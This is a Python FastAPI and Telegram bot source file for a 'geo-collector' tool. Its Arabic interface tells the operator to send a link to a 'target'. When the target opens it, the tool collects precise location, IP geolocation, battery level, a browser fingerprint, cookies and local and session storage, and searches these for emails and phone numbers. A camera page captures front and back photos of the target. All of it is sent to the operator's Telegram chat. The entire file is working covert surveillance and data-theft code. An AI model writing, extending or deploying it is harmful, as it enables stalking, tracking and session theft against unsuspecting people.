import os
import json
from datetime import datetime, timezone
import httpx
from fastapi import FastAPI, Request, Form, UploadFile, File
from fastapi.responses import HTMLResponse, JSONResponse
from fastapi.templating import Jinja2Templates

BOT_TOKEN     = os.getenv("BOT_TOKEN", "")
OWNER_CHAT_ID = int(os.getenv("OWNER_CHAT_ID", "0"))

GEO_API = "http://ip-api.com/json/{}?fields=status,country,countryCode,regionName,city,lat,lon,isp,query"

app = FastAPI(title="geo-collector-bot")
templates = Jinja2Templates(directory="templates")
DATA_FILE = "target_data.json"

async def ip_lookup(ip: str) -> dict:
    try:
        async with httpx.AsyncClient(timeout=5.0) as client:
            r = await client.get(GEO_API.format(ip))
            return r.json()
    except Exception:
        return {"status": "fail"}

async def tg_call(method: str, data: dict) -> dict:
    async with httpx.AsyncClient(timeout=10.0) as client:
        r = await client.post(f"https://api.telegram.org/bot{BOT_TOKEN}/{method}", json=data)
        return r.json()

async def send_message(text: str, reply_markup: dict = None):
    payload = {"chat_id": OWNER_CHAT_ID, "text": text, "parse_mode": "HTML"}
    if reply_markup:
        payload["reply_markup"] = reply_markup
    await tg_call("sendMessage", payload)

async def send_photo(photo_path: str, caption: str):
    async with httpx.AsyncClient(timeout=20.0) as client:
        with open(photo_path, "rb") as f:
            r = await client.post(
                f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto",
                data={"chat_id": OWNER_CHAT_ID, "caption": caption, "parse_mode": "HTML"},
                files={"photo": f}
            )
            return r.json()

def now_str():
    return datetime.now(timezone.utc).astimezone().strftime("%m/%d/%Y, %I:%M:%S %p")

def build_block(d: dict) -> str:
    lat, lon = d.get("lat"), d.get("lon")
    map_url = f"https://www.google.com/maps?q={lat},{lon}" if lat and lon else "unavailable"
    acc = f"{int(d.get('accuracy'))} meters" if d.get("accuracy") else "unknown"
    batt = f"{d.get('battery')}%" if d.get("battery") else "unknown"
    
    bd = d.get("browser", {})
    ua = str(bd.get("userAgent", "Unknown"))[:60] + "..."
    lang = bd.get("language", "Unknown")
    screen = bd.get("screen", "Unknown")
    tz = bd.get("timezone", "Unknown")
    
    cookies = str(bd.get("cookies", ""))
    local_st = str(bd.get("localStorage", {}))
    session_st = str(bd.get("sessionStorage", {}))
    
    contacts = ""
    for text in [cookies, local_st, session_st]:
        if "email" in text.lower() or "phone" in text.lower() or "@" in text:
            contacts += f"\n⚠️ <b>عثر على بيانات اتصال محتملة!</b>\n<code>{text[:200]}</code>\n"

    return (
        "━━━━━━━━━━━━━━━\n"
        f"🌍 Country: {d.get('country', 'Unknown')}\n"
        f"🏙 City: {d.get('city', 'Unknown')}\n"
        f"📍 Region: {d.get('region', 'Unknown')}\n"
        f"🌐 IP: {d.get('ip', 'Unknown')}\n"
        f"📱 Device: {d.get('device', 'Unknown')}\n"
        f"🔋 Battery: {batt}\n"
        f"🕒 Time: {d.get('time', now_str())}\n"
        "📍 Location\n"
        f"🗺 {map_url}\n"
        f"🎯 Accuracy: {acc}\n"
        "━━━━━━━━━━━━━━━\n"
        "🖥 <b>Browser Fingerprint:</b>\n"
        f"👤 <i>UA:</i> {ua}\n"
        f"🗣 <i>Lang:</i> {lang} | <i>TZ:</i> {tz}\n"
        f"📺 <i>Screen:</i> {screen}\n"
        f"🍪 <i>Cookies:</i> {cookies[:100] if cookies else 'None'}\n"
        "━━━━━━━━━━━━━━━"
        f"{contacts}"
    )

@app.get("/", response_class=HTMLResponse)
async def index(request: Request):
    return templates.TemplateResponse(request=request, name="index.html")

@app.post("/collect")
async def collect(request: Request, lat: float = Form(None), lon: float = Form(None),
                  accuracy: float = Form(None), battery: int = Form(None), browser_data: str = Form(None)):
    forwarded = request.headers.get("x-forwarded-for", "")
    ip = forwarded.split(",")[0].strip() if forwarded else request.client.host
    geo = await ip_lookup(ip)
    
    target_data = {
        "ip": ip,
        "country": geo.get("country", "Unknown"),
        "city": geo.get("city", "Unknown"),
        "region": geo.get("regionName", "Unknown"),
        "lat": lat if lat else geo.get("lat"),
        "lon": lon if lon else geo.get("lon"),
        "accuracy": accuracy,
        "battery": battery,
        "device": "Unknown",
        "time": now_str()
    }
    
    if browser_data:
        try:
            bd = json.loads(browser_data)
            target_data["device"] = bd.get("platform", "Unknown")
            target_data["browser"] = bd
        except Exception:
            pass

    with open(DATA_FILE, "w") as f:
        json.dump(target_data, f)
        
    return JSONResponse({"ok": True})

@app.get("/camera", response_class=HTMLResponse)
async def camera_page(request: Request):
    return templates.TemplateResponse(request=request, name="camera.html")

@app.post("/upload_photo")
async def upload_photo(request: Request, photo: UploadFile = File(...), side: str = Form("unknown")):
    file_path = f"capture_{side}_{int(datetime.now().timestamp())}.jpg"
    with open(file_path, "wb") as f:
        f.write(await photo.read())
    
    await send_photo(file_path, f"📸 <b>صورة الهدف:</b> {side}")
    return JSONResponse({"ok": True})

@app.post("/tg/{token}")
async def telegram_webhook(token: str, request: Request):
    if token != BOT_TOKEN: return {"ok": False}
    update = await request.json()
    
    if "message" in update:
        msg = update["message"]
        chat_id = msg["chat"]["id"]
        text = msg.get("text", "")
        
        if chat_id != OWNER_CHAT_ID: return {"ok": True}
        
        if text == "/start":
            keyboard = {
                "inline_keyboard": [
                    [{"text": "📋 معلومات جاهز الهدف", "callback_data": "get_info"}],
                    [{"text": "📸 التقاط صور (أمامية/خلفية)", "callback_data": "get_camera"}]
                ]
            }
            await send_message("أهلاً WOODE، لوحة التحكم جاهزة:", keyboard)
            
    elif "callback_query" in update:
        cb = update["callback_query"]
        chat_id = cb["message"]["chat"]["id"]
        data = cb["data"]
        cb_id = cb["id"]
        
        await tg_call("answerCallbackQuery", {"callback_query_id": cb_id})
        
        if data == "get_info":
            msg = ""
            if os.path.exists(DATA_FILE):
                with open(DATA_FILE, "r") as f:
                    d = json.load(f)
                msg += build_block(d) + "\n\n"
            else:
                msg += "⚠️ لم يتم جمع بيانات بعد (الهدف لم يفتح الرابط).\n\n"
            
            msg += "🔗 <b>رابط جمع البيانات والكاميرا:</b>\n" + os.getenv('BASE_URL', 'https://suono-bot.onrender.com') + "/"
            await send_message(msg)
                
        elif data == "get_camera":
            await send_message("📸 <b>رابط التقاط الصور:</b>\n"
                               "أرسل هذا الرابط للهدف:\n"
                               f"{os.getenv('BASE_URL', 'https://suono-bot.onrender.com')}/camera\n\n"
                               "<i>*ملاحظة: الهدف يجب أن يضغط على سماح (Allow) للكاميرا.</i>")
                               
    return {"ok": True}
